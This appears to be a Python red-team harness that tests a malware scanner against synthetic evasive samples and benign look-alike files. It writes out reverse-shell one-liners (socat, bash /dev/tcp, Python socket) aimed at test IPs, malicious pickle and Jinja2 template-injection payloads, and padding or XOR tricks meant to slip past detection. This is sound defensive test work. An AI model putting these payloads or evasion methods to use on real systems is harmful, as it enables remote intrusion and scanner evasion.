#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Wargame — Round 2 Unseen Generalization Audit (Law 5).

Tests 16 brand-new unseen adversarial probes + 5 brand-new minimal-pair benign twins
disjoint in SHA-256 from BOTH `hearthprobe_deep_corpus.json` AND Round 1 (`rt1_results.json`).

100% benign synthetic fixtures (RFC 2606 *.example, RFC 5737 TEST-NET IPs, mock keys).
Zero malware executed, zero EICAR on disk, strictly read-only over HearthAV/.
"""

from __future__ import annotations

import argparse
import hashlib
import io
import json
import os
import platform
import shutil
import struct
import subprocess
import sys
import tempfile
import time
import zipfile
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
SRC_ROOT = REPO_ROOT / "HearthAV" / "src"
for _p in (SRC_ROOT, *sorted(d for d in SRC_ROOT.iterdir() if d.is_dir())):
    _sp = str(_p)
    if _sp not in sys.path:
        sys.path.insert(0, _sp)

import hearthprobe_deep as hpd  # noqa: E402
import hearthprobe_deep_rules as hpr  # noqa: E402
import hearthprobe_deep_stream as hps  # noqa: E402

CORPUS_JSON = REPO_ROOT / "research" / "hearthprobe_deep_v1" / "corpus" / "hearthprobe_deep_corpus.json"
RT1_JSON = REPO_ROOT / "research" / "hearthprobe_deep_v1" / "redteam" / "rt1_results.json"


def _sha256(blob: bytes | str) -> str:
    raw = blob.encode("utf-8", errors="surrogateescape") if isinstance(blob, str) else blob
    return hashlib.sha256(raw).hexdigest()


def _load_hashes_from_json(path: Path) -> set[str]:
    out: set[str] = set()
    if not path.is_file():
        return out
    data = json.loads(path.read_text(encoding="utf-8"))

    def _walk(obj: Any) -> None:
        if isinstance(obj, dict):
            for k, v in obj.items():
                if "sha256" in k and isinstance(v, str):
                    out.add(v.lower())
                else:
                    _walk(v)
        elif isinstance(obj, list):
            for item in obj:
                _walk(item)

    _walk(data)
    return out


def _xor_bytes(data: bytes, key: bytes) -> bytes:
    kl = len(key)
    return bytes(b ^ key[i % kl] for i, b in enumerate(data))


def _make_elf64(tag: bytes, *, nop_sled: int = 0) -> bytes:
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    hdr = struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0)
    ph = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 512, 512, 0x1000)
    stub = (
        b"\x55\x48\x89\xe5\x48\x83\xec\x20"
        b"\x48\xc7\xc0\x29\x00\x00\x00\x0f\x05"
        b"\x48\xc7\xc0\x2a\x00\x00\x00\x0f\x05"
        b"\x48\xc7\xc0\x3b\x00\x00\x00\x0f\x05"
        b"\x00/bin/sh\x00203.0.113.199\x00rt2.example\x00"
        + tag
    )
    sled = b"\x90" * nop_sled
    return e_ident + hdr + ph + stub + sled


def _make_zip_with_comment(members: list[tuple[str, bytes]], comment: bytes = b"") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        for name, data in members:
            zf.writestr(name, data)
        if comment:
            zf.comment = comment
    return buf.getvalue()


def _make_safetensors(header_obj: Any, body: bytes = b"") -> bytes:
    raw = json.dumps(header_obj).encode("utf-8")
    return struct.pack("<Q", len(raw)) + raw + body


def _make_gguf(version: int, kvs: list[tuple[str, int, Any]]) -> bytes:
    out = bytearray(b"GGUF")
    out.extend(struct.pack("<IQQ", version, 0, len(kvs)))

    def _wstr(s: str) -> None:
        sb = s.encode("utf-8")
        out.extend(struct.pack("<Q", len(sb)) + sb)

    for key, vtype, val in kvs:
        _wstr(key)
        out.extend(struct.pack("<I", vtype))
        if vtype == 8:
            _wstr(val)
        elif vtype == 9:
            elem_t, items = val
            out.extend(struct.pack("<IQ", elem_t, len(items)))
            for it in items:
                if elem_t == 8:
                    _wstr(it)
    return bytes(out)


def _record(
    results: list[dict[str, Any]],
    *,
    probe_id: str,
    rc_group: str,
    kind: str,
    passed: bool,
    payload_sha256: str,
    details: dict[str, Any],
    elapsed_ms: float = 0.0,
) -> None:
    results.append({
        "id": probe_id,
        "rc_group": rc_group,
        "kind": kind,
        "passed": bool(passed),
        "sha256": payload_sha256,
        "elapsed_ms": round(elapsed_ms, 3),
        "details": details,
    })


def main() -> int:
    parser = argparse.ArgumentParser(description="HearthProbe Deep v1 Red-Team Round 2 Generalization")
    parser.add_argument("--output", type=Path, required=True)
    args = parser.parse_args()

    corpus_hashes = _load_hashes_from_json(CORPUS_JSON)
    rt1_hashes = _load_hashes_from_json(RT1_JSON)

    results: list[dict[str, Any]] = []
    tmp = Path(tempfile.mkdtemp(prefix="hpd1_rt2_"))
    t_all = time.perf_counter()
    try:
        # 1. RC-01 & RC-10: ZIP with 12-byte zero comment + evil pickle; Safetensors 24B unref payload; clean 8B zero pad
        evil_pkl_p4 = b"\x80\x04cposix\nsystem\n\x8c\x12echo rt2_zip_nulok\x85R."
        z_nul = _make_zip_with_comment([("archive/data.pkl", evil_pkl_p4), ("archive/data/0", b"\x00" * 32)], comment=b"\x00" * 12)
        t0 = time.perf_counter()
        dp_z = hpd.deep_probe_bytes(z_nul, name="rt2_model.pt")
        _record(results, probe_id="r2_zip_trailing_nul_comment_evil", rc_group="RC-01", kind="adv",
                passed=bool(dp_z["detected"]), payload_sha256=_sha256(z_nul),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"detected": dp_z["detected"], "tier": dp_z["tier"], "findings": dp_z["findings"]})

        st_24b = _make_safetensors({"w": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]}},
                                   b"\x00" * 16 + b"\x00" * 8 + b"#!/bin/sh\necho rt2\n"[:16])
        t0 = time.perf_counter()
        sr_24 = hpr.audit_safetensors_bytes(st_24b)
        dp_24 = hpd.deep_probe_bytes(st_24b, name="rt2_over.safetensors")
        _record(results, probe_id="r2_safetensors_24b_unreferenced_payload", rc_group="RC-10", kind="adv",
                passed=bool(sr_24["threat"]) and bool(dp_24["detected"]), payload_sha256=_sha256(st_24b),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"st_threat": sr_24["threat"], "st_findings": sr_24["findings"],
                         "dp_detected": dp_24["detected"], "dp_findings": dp_24["findings"]})

        st_align = _make_safetensors({"w1": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]}}, b"\x00" * 24)
        t0 = time.perf_counter()
        sr_al = hpr.audit_safetensors_bytes(st_align)
        dp_al = hpd.deep_probe_bytes(st_align, name="rt2_align.safetensors")
        _record(results, probe_id="r2_twin_safetensors_8b_zero_align_pad", rc_group="RC-01+RC-10", kind="twin",
                passed=(not sr_al["threat"]) and (not dp_al["detected"]), payload_sha256=_sha256(st_align),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"st_threat": sr_al["threat"], "st_findings": sr_al["findings"],
                         "dp_detected": dp_al["detected"], "dp_findings": dp_al["findings"]})

        # 2. RC-02: Benign structured text twins (YAML, TOML, XML/HTML, SQL dump)
        yaml_doc = (
            "apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: hearth-rt2\n  namespace: staging\n"
            "spec:\n  replicas: 3\n  template:\n    spec:\n      containers:\n"
            + "".join(f"        - name: svc-{i}\n          image: registry.example/app:{i}.0\n          ports:\n            - containerPort: {8000 + i}\n" for i in range(40))
        ).encode("utf-8")
        toml_doc = (
            "[package]\nname = \"rt2-service\"\nversion = \"2.1.0\"\nedition = \"2021\"\n\n"
            + "".join(f"[services.node_{i}]\nhost = \"node{i}.example\"\nport = {9000 + i}\ntls = true\nretries = 3\ntimeout_ms = {100 + i}\n\n" for i in range(40))
        ).encode("utf-8")
        xml_html_doc = (
            "<!DOCTYPE html><html lang=\"en\"><head><title>RT2 Status</title></head><body>\n"
            + "".join(f"<div class=\"row\" data-id=\"{i}\"><span class=\"host\">srv-{i}.example</span><span class=\"code\">200</span><a href=\"https://status.example/n/{i}\">view</a></div>\n" for i in range(40))
            + "</body></html>\n"
        ).encode("utf-8")
        sql_doc = (
            "-- Synthetic RT2 database schema export\nCREATE TABLE events (id INT PRIMARY KEY, host TEXT, code INT, note TEXT);\n"
            + "".join(f"INSERT INTO events VALUES ({i}, 'db-{i}.example', 200, 'healthcheck ok');\n" for i in range(60))
        ).encode("utf-8")
        for tid, ext, blob in (
            ("r2_twin_yaml", "deploy.yaml", yaml_doc),
            ("r2_twin_toml", "config.toml", toml_doc),
            ("r2_twin_xml_html", "status.html", xml_html_doc),
            ("r2_twin_sql_dump", "dump.sql", sql_doc),
        ):
            t0 = time.perf_counter()
            it = hpr.analyze_block_info_theory(blob)
            dp = hpd.deep_probe_bytes(blob, name=ext)
            _record(results, probe_id=tid, rc_group="RC-02", kind="twin",
                    passed=(not it["detected"]) and (not dp["detected"]), payload_sha256=_sha256(blob),
                    elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                    details={"it_detected": it["detected"], "it_findings": it["findings"],
                             "dp_detected": dp["detected"], "dp_tier": dp["tier"], "dp_findings": dp["findings"]})

        # 3. RC-12: Binary ELF XOR (prime 17, prime 23, and 0x90 NOP-sled key len 11)
        for pid, kl, nop_len, key_seed in (
            ("r2_xor_prime17_elf", 17, 1024, 17),
            ("r2_xor_prime23_elf", 23, 1536, 23),
            ("r2_xor_nopsled_x86_len11", 11, 4096, 11),
        ):
            elf_b = _make_elf64(f"rt2-xor-{kl}".encode(), nop_sled=nop_len)
            key = bytes(((i * 43 + key_seed * 19 + 5) & 0xFF) or 0x5A for i in range(kl))
            ct = _xor_bytes(elf_b, key)
            t0 = time.perf_counter()
            xr = hpr.detect_repeating_xor(ct)
            _record(results, probe_id=pid, rc_group="RC-12", kind="adv",
                    passed=bool(xr["detected"]), payload_sha256=_sha256(ct),
                    elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                    details={"actual_kl": kl, "est_kl": xr["key_len"], "ioc_ratio": xr["ioc_ratio"],
                             "detected": xr["detected"], "magic_match": xr.get("magic_match", False)})

        # 4. RC-07/08/09: Disguised protocol-1/.dat and protocol-3/.raw ZIP members + EXT1/NEWOBJ_EX/LONG_BINPUT flood
        evil_p1 = b"\x80\x01cposix\nsystem\n(S'echo rt2_p1'\ntR."
        z_p1 = _make_zip_with_comment([("model/weights.dat", evil_p1), ("model/meta.txt", b"ok\n")])
        t0 = time.perf_counter()
        dp_p1 = hpd.deep_probe_bytes(z_p1, name="rt2_bundle.npz")
        _record(results, probe_id="r2_pt_proto1_disguised_dat", rc_group="RC-08+RC-09", kind="adv",
                passed=bool(dp_p1["detected"]), payload_sha256=_sha256(z_p1),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"detected": dp_p1["detected"], "tier": dp_p1["tier"], "findings": dp_p1["findings"]})

        evil_p3 = b"\x80\x03csubprocess\nPopen\n(X\x0c\x00\x00\x00echo rt2_p3_\x85R."
        z_p3 = _make_zip_with_comment([("archive/blob.raw", evil_p3)])
        t0 = time.perf_counter()
        dp_p3 = hpd.deep_probe_bytes(z_p3, name="rt2_weights.ckpt")
        _record(results, probe_id="r2_pt_proto3_disguised_blob", rc_group="RC-08+RC-09", kind="adv",
                passed=bool(dp_p3["detected"]), payload_sha256=_sha256(z_p3),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"detected": dp_p3["detected"], "tier": dp_p3["tier"], "findings": dp_p3["findings"]})

        flood_pkl = bytearray(b"\x80\x04")
        for i in range(4120):
            flood_pkl.extend(b"K\x02r" + struct.pack("<I", i) + b"0")
        flood_pkl.extend(b"\x82\x01\x8c\x02osr" + struct.pack("<I", 4121) + b"\x8c\x06systemr" + struct.pack("<I", 4122) + b"00j" + struct.pack("<I", 4121) + b"j" + struct.pack("<I", 4122) + b"\x93)}\x92.")
        t0 = time.perf_counter()
        pr_fl = hpr.audit_pickle_bytes(bytes(flood_pkl))
        dp_fl = hpd.deep_probe_bytes(bytes(flood_pkl), name="rt2_ext_flood.pkl")
        _record(results, probe_id="r2_pkl_ext1_newobj_ex_long_binput_flood", rc_group="RC-07", kind="adv",
                passed=bool(pr_fl["threat"]) and bool(dp_fl["detected"]), payload_sha256=_sha256(bytes(flood_pkl)),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"pkl_threat": pr_fl["threat"], "pkl_findings": pr_fl["findings"],
                         "dp_detected": dp_fl["detected"], "dp_findings": dp_fl["findings"]})

        # 5. RC-11: GGUF v2/v3 Jinja2 SSTI split across {% set %}, array idx 1024, >1000-char expr
        g_split = _make_gguf(2, [("tokenizer.chat_template", 8, "{% set a = cycler %}{% set b = a|attr('__init__') %}{{ b }}")])
        g_idx = _make_gguf(3, [("custom.extra_prompts", 9, (8, ["rt2_ok"] * 1024 + ["{{ lipsum.__globals__.os.popen('id') }}"]))])
        g_long = _make_gguf(3, [("tokenizer.chat_template", 8, "{{ '" + ("x" * 1200) + "' ~ os.popen('echo rt2') }}")])
        for pid, gblob in (
            ("r2_gguf_v2_set_var_split_ssti", g_split),
            ("r2_gguf_v3_array_idx_1024_ssti", g_idx),
            ("r2_gguf_v3_long_expr_1200_ssti", g_long),
        ):
            t0 = time.perf_counter()
            gr = hpr.audit_gguf_bytes(gblob)
            dp_g = hpd.deep_probe_bytes(gblob, name="rt2.gguf")
            _record(results, probe_id=pid, rc_group="RC-11", kind="adv",
                    passed=bool(gr["threat"]) and bool(dp_g["detected"]), payload_sha256=_sha256(gblob),
                    elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                    details={"gguf_threat": gr["threat"], "gguf_findings": gr["findings"],
                             "dp_detected": dp_g["detected"], "dp_findings": dp_g["findings"]})

        # 6. RC-04/05/06: 25 mixed curl+wget decoys hiding socat or python3 -c past 2 MiB; 2.5 MiB prose/comment prepend
        def _build_mixed_flood(tail_payload: bytes) -> bytes:
            buf = bytearray()
            for i in range(25):
                tool = "curl" if i % 2 == 0 else "wget"
                line = f"# rt2 doc ref {i}: {tool} https://manual.example/chapter-{i}\n".encode("ascii")
                buf.extend(line + b" " * (98304 - len(line)))
            buf.extend(tail_payload)
            buf.extend(b"\n# rt2 end\n" * 64)
            return bytes(buf)

        socat_buf = _build_mixed_flood(b"socat TCP:198.51.100.55:4444 EXEC:/bin/sh,pty,stderr,setsid,sigint,sane\n")
        socat_fp = tmp / "rt2_flood_socat.sh"
        socat_fp.write_bytes(socat_buf)
        t0 = time.perf_counter()
        rs_soc = hps.stream_deep_scan(socat_fp, power="ac")
        _record(results, probe_id="r2_anchor_flood_25_mixed_socat", rc_group="RC-04+RC-05", kind="adv",
                passed=bool(rs_soc["detected"]), payload_sha256=_sha256(socat_buf),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"detected": rs_soc["detected"], "tier": rs_soc["tier"], "score": rs_soc["score"],
                         "offsets": rs_soc["localized_offsets"], "findings": rs_soc["findings"]})

        py_in_buf = _build_mixed_flood(b"python3 -c 'import socket,os,subprocess;s=socket.socket();s.connect((\"203.0.113.66\",4444));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\"])'\n")
        py_in_fp = tmp / "rt2_flood_pyinline.sh"
        py_in_fp.write_bytes(py_in_buf)
        t0 = time.perf_counter()
        rs_py = hps.stream_deep_scan(py_in_fp, power="ac")
        _record(results, probe_id="r2_anchor_flood_25_mixed_py_inline", rc_group="RC-04+RC-05", kind="adv",
                passed=bool(rs_py["detected"]), payload_sha256=_sha256(py_in_buf),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"detected": rs_py["detected"], "tier": rs_py["tier"], "score": rs_py["score"],
                         "offsets": rs_py["localized_offsets"], "findings": rs_py["findings"]})

        # 2.5 MiB comment/prose-prepended Python revshell
        pad_line = b"# rt2 large documentation block line for 2.5 MiB sliding window verification ok\n"
        pad_2p5m = (pad_line * ((int(2.5 * 1024 * 1024) // len(pad_line)) + 1))[: int(2.5 * 1024 * 1024)]
        py_2p5m = pad_2p5m + b"\nimport socket, os, subprocess\ns = socket.socket()\ns.connect(('192.0.2.88', 4444))\nos.dup2(s.fileno(), 0)\nsubprocess.call(['/bin/sh', '-i'])\n"
        t0 = time.perf_counter()
        dp_2p5 = hpd.deep_probe_bytes(py_2p5m, name="rt2_huge_prefix.py")
        _record(results, probe_id="r2_2p5m_comment_prepended_py", rc_group="RC-06", kind="adv",
                passed=bool(dp_2p5["detected"]), payload_sha256=_sha256(py_2p5m),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"detected": dp_2p5["detected"], "tier": dp_2p5["tier"], "score": dp_2p5["score"],
                         "findings": dp_2p5["findings"]})

        # 7. RC-03: Chained/nested symlink & /proc/self/fd non-regular target for stream_deep_scan
        real_t = tmp / "rt2_real.txt"
        real_t.write_bytes(b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.123/4444 0>&1\n")
        sym_b = tmp / "rt2_link_b"
        sym_a = tmp / "rt2_link_a"
        sym_b.symlink_to(real_t)
        sym_a.symlink_to(sym_b)
        t0 = time.perf_counter()
        rs_sym = hps.stream_deep_scan(sym_a, power="ac")
        _record(results, probe_id="r2_stream_chained_symlink", rc_group="RC-03", kind="adv",
                passed=("file:not_regular" in rs_sym["limits"] and rs_sym["bytes_scanned"] == 0 and not rs_sym["detected"]),
                payload_sha256=_sha256(b"rt2:chained_symlink"),
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
                details={"limits": rs_sym["limits"], "bytes_scanned": rs_sym["bytes_scanned"],
                         "detected": rs_sym["detected"]})

        fd_code = (
            f"import sys, json; sys.path.insert(0, {str(SRC_ROOT / 'scanning')!r}); "
            "import hearthprobe_deep_stream as hps; "
            "r = hps.stream_deep_scan('/proc/self/fd/0', power='ac'); "
            "print(json.dumps({'limits': r['limits'], 'bytes_scanned': r['bytes_scanned'], 'detected': r['detected']}))"
        )
        t0 = time.perf_counter()
        try:
            sp = subprocess.run([sys.executable, "-c", fd_code], stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=2.0)
            out = json.loads(sp.stdout) if sp.returncode == 0 else {"rc": sp.returncode, "stderr": sp.stderr[:200]}
            ok = sp.returncode == 0 and ("file:not_regular" in out.get("limits", []) or out.get("bytes_scanned", 0) == 0)
            _record(results, probe_id="r2_stream_proc_self_fd_nonregular", rc_group="RC-03", kind="adv",
                    passed=ok, payload_sha256=_sha256(b"rt2:proc_self_fd_0"),
                    elapsed_ms=(time.perf_counter() - t0) * 1000.0, details=out)
        except subprocess.TimeoutExpired:
            _record(results, probe_id="r2_stream_proc_self_fd_nonregular", rc_group="RC-03", kind="adv",
                    passed=False, payload_sha256=_sha256(b"rt2:proc_self_fd_0"),
                    elapsed_ms=2000.0, details={"error": "TIMEOUT"})
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    total_ms = round((time.perf_counter() - t_all) * 1000.0, 2)
    adv_items = [r for r in results if r["kind"] == "adv"]
    twin_items = [r for r in results if r["kind"] == "twin"]
    adv_pass = sum(1 for r in adv_items if r["passed"])
    twin_pass = sum(1 for r in twin_items if r["passed"])
    overlap_corpus = [r["id"] for r in results if r["sha256"].lower() in corpus_hashes]
    overlap_rt1 = [r["id"] for r in results if r["sha256"].lower() in rt1_hashes]
    un = os.uname()

    summary = {
        "kernel": {
            "sysname": un.sysname,
            "release": un.release,
            "version": un.version,
            "machine": un.machine,
            "python": platform.python_version(),
        },
        "counts": {
            "total_records": len(results),
            "adv_probes": len(adv_items),
            "adv_passed": adv_pass,
            "adv_failed": len(adv_items) - adv_pass,
            "benign_twins": len(twin_items),
            "twins_passed": twin_pass,
            "twins_fp": len(twin_items) - twin_pass,
            "twin_fpr_pct": round(100.0 * (len(twin_items) - twin_pass) / max(1, len(twin_items)), 2),
        },
        "corpus_sha256_count": len(corpus_hashes),
        "corpus_sha256_overlap_count": len(overlap_corpus),
        "rt1_sha256_count": len(rt1_hashes),
        "rt1_sha256_overlap_count": len(overlap_rt1),
        "total_elapsed_ms": total_ms,
        "failed_ids": [r["id"] for r in results if not r["passed"]],
    }

    args.output.parent.mkdir(parents=True, exist_ok=True)
    args.output.write_text(json.dumps({"summary": summary, "results": results}, indent=2), encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
